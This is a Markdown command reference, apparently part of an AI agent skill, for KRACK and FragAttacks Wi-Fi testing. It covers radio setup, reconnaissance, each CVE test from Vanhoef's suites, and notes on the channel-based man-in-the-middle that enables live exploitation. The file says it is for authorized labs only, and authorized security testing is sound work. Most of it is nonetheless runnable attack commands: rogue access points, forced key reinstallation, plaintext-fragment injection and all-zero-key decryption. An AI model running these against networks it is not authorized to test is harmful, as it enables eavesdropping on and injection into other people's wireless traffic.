# KRACK & FragAttacks Command Arsenal — `godmode-krack-fragattacks`

Exhaustive, copy-paste command set for key-reinstallation (KRACK) and frame fragmentation/aggregation (FragAttacks) testing. Authorized/owned-lab targets only — these run a rogue AP, force reconnects, and inject on licensed Wi-Fi channels. `SKILL.md` holds the curated subset, the CVE map, and the decision flow — this file is the long tail. Vanhoef's suites are the ground truth; flag names drift between commits, so always confirm with `--help` and the repo README.

Legend: `wlan0` = attacker test radio, `wlan1`/`wlan2` = second monitor/AP radios, `<AP>` = target BSSID, `<CH>` = channel, `<CLIENT>` = victim STA MAC.

---

## 0. Rig: hardware, drivers, isolation

KRACK/FragAttacks are exquisitely sensitive to the radio. A card that silently reorders or drops injected frames produces **false negatives** — "not vulnerable" when the target actually is. Use the author-recommended chipsets and validate with the suite's own sanity test before trusting any verdict.

| Role | Recommended chipset | Driver | Why |
|---|---|---|---|
| Attacker AP / rogue | Atheros AR9271 (2.4), ath9k/ath10k, mt76 | `ath9k_htc`, `ath10k`, `mt76` | reliable injection + AP mode; Vanhoef's `hostap` fork patched for these drivers |
| Second monitor | same family | same | channel-based MitM needs a 2nd radio on the real channel |
| Client-under-test | the real target | its own | patch state is per-supplicant/driver — test the actual device |

```bash
# confirm the driver supports AP + monitor + injection
iw list | grep -A12 "Supported interface modes"     # need: AP, monitor
sudo airmon-ng                                        # PHY/iface/driver/chipset
# disable power save and hardware offloads that corrupt injection timing
sudo iw dev wlan0 set power_save off
# isolate: do this in an RF-shielded box or a quiet lab; CSA + forced reconnects are loud
sudo iw reg set <CC>                                  # regulatory domain of the TEST SITE
```

## 1. Capability recon (what handshakes/features expose which CVE)

```bash
# cipher + PMF + 11r/TDLS/WNM from beacons & assoc
sudo airodump-ng --band abg -w recon wlan0mon
sudo tshark -i wlan0mon -Y 'wlan.fc.type_subtype==0x08' \
  -T fields -e wlan.ssid -e wlan.rsn.akms \
  -e wlan.rsn.capabilities.mfpc -e wlan.rsn.capabilities.mfpr \
  -e wlan.rsn.capabilities.ptksa_replay_counter
# 802.11r (FT) present?  -> CVE-2017-13082 (the most reliable KRACK variant, no disconnect needed)
sudo tshark -i wlan0mon -Y 'wlan.tag.number==54'        # Mobility Domain element (54) = FT enabled
# TKIP negotiated?  -> GCMP/TKIP keystream-reuse decryption is far worse than CCMP (replay only)
sudo tshark -i wlan0mon -Y 'wlan.rsn.pcs.type==2'       # 2 = TKIP
```

Reading it: **PMF required** does NOT stop KRACK/FragAttacks (it protects management frames, not key install or fragment reassembly) but it blocks spoofed deauth, so plan the MitM around CSA rather than eviction. **FT/11r** → prioritise `krack-ft-test.py`. **TKIP/GCMP** → keystream reuse enables forging; **CCMP** → mostly replay + one-directional decrypt.

## 2. KRACK — key-reinstallation test suite

```bash
git clone https://github.com/vanhoefm/krackattacks-scripts
cd krackattacks-scripts/krackattack
./build.sh && ./pysetup.sh            # patched hostapd + python venv (once)
sudo ./disable-hwcrypto.sh            # software crypto, then reboot (undo: ./reenable-hwcrypto.sh)
# every session: disable Wi-Fi in NetworkManager, then
sudo rfkill unblock wifi
sudo su                                # root shell, then inside it:
source venv/bin/activate
# set interface= in hostapd/hostapd.conf; the target client joins SSID "testnetwork" / PSK "abcdefgh" and must use DHCP
./krack-test-client.py --replay-broadcast   # 1. accepts replayed broadcast frames?
./krack-test-client.py --group --gtkinit    # 2. group-key handshake installs GTK with given RSC?
./krack-test-client.py --group              # 3. GTK reinstall in group-key handshake (CVE-2017-13080)
./krack-test-client.py                      # 4. PTK reinstall in 4-way handshake (CVE-2017-13077)
./krack-test-client.py --tptk               # 5. same, after a forged M1 (temporary PTK variant)
./krack-test-client.py --tptk-rand          # 6. same, forged M1 with random ANonce
./krack-test-client.py --gtkinit            # 7. 4-way handshake installs GTK with given RSC?
# AP side, 802.11r FT (CVE-2017-13082): wrap your own wpa_supplicant, then roam with wpa_cli
./krack-ft-test.py wpa_supplicant -D nl80211 -i wlan0 -c network.conf   # network.conf uses key_mgmt=FT-PSK
```

Verdict strings: `"IV reuse detected (IV=...)! Client is vulnerable to (part of) the KRACK attack"` or, worst case on `wpa_supplicant` 2.4–2.6 / Android 6, `"all-zero encryption key (TK) installed"` — the client reinstalled an **all-zero TK**, so traffic is decryptable with a known key. `"Client DOESN'T reinstall..."` = that handshake variant is patched (test the others before concluding patched).

```bash
# all-zero-TK confirmation (Android 6 / wpa_supplicant 2.4-2.6): decrypt with the zero key
# capture the post-reinstall data frames, then in Wireshark set the PTK/TK to all-zero.
```

## 3. FragAttacks — fragmentation/aggregation test suite

```bash
git clone https://github.com/vanhoefm/fragattacks.git fragattacks
cd fragattacks/research && ./build.sh && ./pysetup.sh    # patched hostap + venv (once)
# every session: disable Wi-Fi in NetworkManager, optionally ./droptraffic.sh, then
sudo su                                # root shell, then inside it:
source venv/bin/activate
# Testing a CLIENT: add --ap (tool hosts SSID "testnetwork" / PSK "abcdefgh"; client must use DHCP).
# Testing an AP: put its credentials in research/client.conf and omit --ap.
# Mixed mode (one patched card) shown; injection mode adds --inject wlan1.
./fragattack.py wlan0 --ap ping                    # SANITY: must print TEST COMPLETED SUCCESSFULLY
./fragattack.py wlan0 --ap ping I,E,E              # SANITY: normal fragmented ping
./fragattack.py wlan0 --ap ping-frag-sep           # fragments separated by another frame

# --- design flaws ---
./fragattack.py wlan0 --ap ping I,E --amsdu        # accepts non-SPP A-MSDU (CVE-2020-24588)
./fragattack.py wlan0 --ap amsdu-inject            # simulated A-MSDU injection (amsdu-inject-bad if parsing differs)
./fragattack.py wlan0 --ap ping I,F,BE,AE          # mixed key (CVE-2020-24587); add --pn-per-qos if needed
./fragattack.py wlan0 --ap ping I,E,R,AE           # fragment cache (CVE-2020-24586); --full-recon variant too

# --- implementation flaws (often the most practical) ---
./fragattack.py wlan0 --ap ping I,E,E --inc-pn 2   # non-consecutive PNs (CVE-2020-26146)
./fragattack.py wlan0 --ap ping I,E,P              # mixed plain/encrypted fragments (CVE-2020-26147)
./fragattack.py wlan0 --ap ping I,P                # plaintext frame accepted (CVE-2020-26140/26143)
./fragattack.py wlan0 --ap ping I,P,P              # plaintext fragments accepted
./fragattack.py wlan0 --ap ping I,D,P --bcast-ra   # plaintext broadcast fragment (CVE-2020-26145)
./fragattack.py wlan0 --ap eapol-amsdu I,P         # plaintext A-MSDU cloaked as EAPOL (CVE-2020-26144)
./fragattack.py wlan0 eapol-inject 00:11:22:33:44:55   # AP forwards EAPOL before auth (CVE-2020-26139); tcpdump on 2nd device
```

Verdict: `TEST COMPLETED SUCCESSFULLY` means the injection/reassembly path was accepted → **vulnerable** to that test's CVE; `Test timed out! Retry to be sure, or manually check result` means not shown vulnerable (retry cache tests several times). Tests marked "use tcpdump" in the upstream README are judged on the victim's own capture. Record which test passed; each maps to a specific CVE row in `SKILL.md`.

## 4. Channel-based MitM (the enabler for live exploitation)

```bash
# Exploiting (not just testing) needs a MitM that can withhold/delay/forward frames WITHOUT breaking
# encryption. The public test scripts do NOT build one: krack-test-client.py hosts its own AP and
# fragattack.py connects/hosts directly. The channel-based MitM is described in the CCS 2017 paper.
# Conceptual form (hostapd rogue on CH_B, real AP on CH_A, CSA to move the client):
#   rogue AP: same SSID + BSSID, channel CH_B
#   relay encrypted frames A<->B, choosing when to drop the client's handshake ACK so the AP
#   retransmits message 3 -> client reinstalls PTK at the chosen moment.
```

## 5. Proving impact (safe PoC) + capture

```bash
# nonce/IV reuse evidence: two encrypted frames sharing a PN after a forced reinstall
sudo tshark -i wlan0mon -Y "wlan.ccmp.extiv" -T fields -e wlan.sa -e wlan.ccmp.extiv | sort | uniq -d
# FragAttacks: the suite's own "received ping" line is the definitive, non-destructive proof.
# Injection PoC: inject ONE uniquely-tagged ICMP echo to a host YOU control; show it arrive.
#   Never inject into live client sessions or alter real traffic.
```

## 6. Patch-state verification (do NOT infer from OS version)

```bash
# wpa_supplicant / hostapd version on a Linux target (KRACK fixed broadly in 2.7; 2.6 vulnerable)
wpa_supplicant -v ; hostapd -v
# Linux kernel mac80211 FragAttacks fixes landed 2021-05 (5.12.x+ backports): check distro errata
# Embedded/IoT: there is no shortcut — read the vendor firmware advisory per CVE.
```

Known fix landmarks (verify per device against the vendor advisory before writing "patched"):

| Stack | KRACK (2017) | FragAttacks (2021) |
|---|---|---|
| `wpa_supplicant`/`hostapd` | fixed 2.7 (2.6 vuln; 2.4–2.6 all-zero-TK) | patches 2021-05 (w1.fi/security/2020-1) |
| Linux kernel `mac80211` | n/a (supplicant) | fixes merged ~5.12, backported to LTS 2021-05 |
| Android | patched Dec 2017 bulletin onward | Android Security Bulletin 2021 onward |
| Windows / Apple | 2017 Oct/Nov updates | 2021 platform updates |
| Embedded Wi-Fi (RTOS/IoT) | frequently **unpatched** | frequently **unpatched** — test the impl bugs first |

---

## Tool index

- krackattacks-scripts — https://github.com/vanhoefm/krackattacks-scripts
- fragattacks — https://github.com/vanhoefm/fragattacks
- hostap (upstream, for version/advisory) — https://w1.fi/
- aircrack-ng (recon/injection test) — https://www.aircrack-ng.org/
- Wireshark/tshark (frame analysis, decrypt with recovered keys) — https://www.wireshark.org/
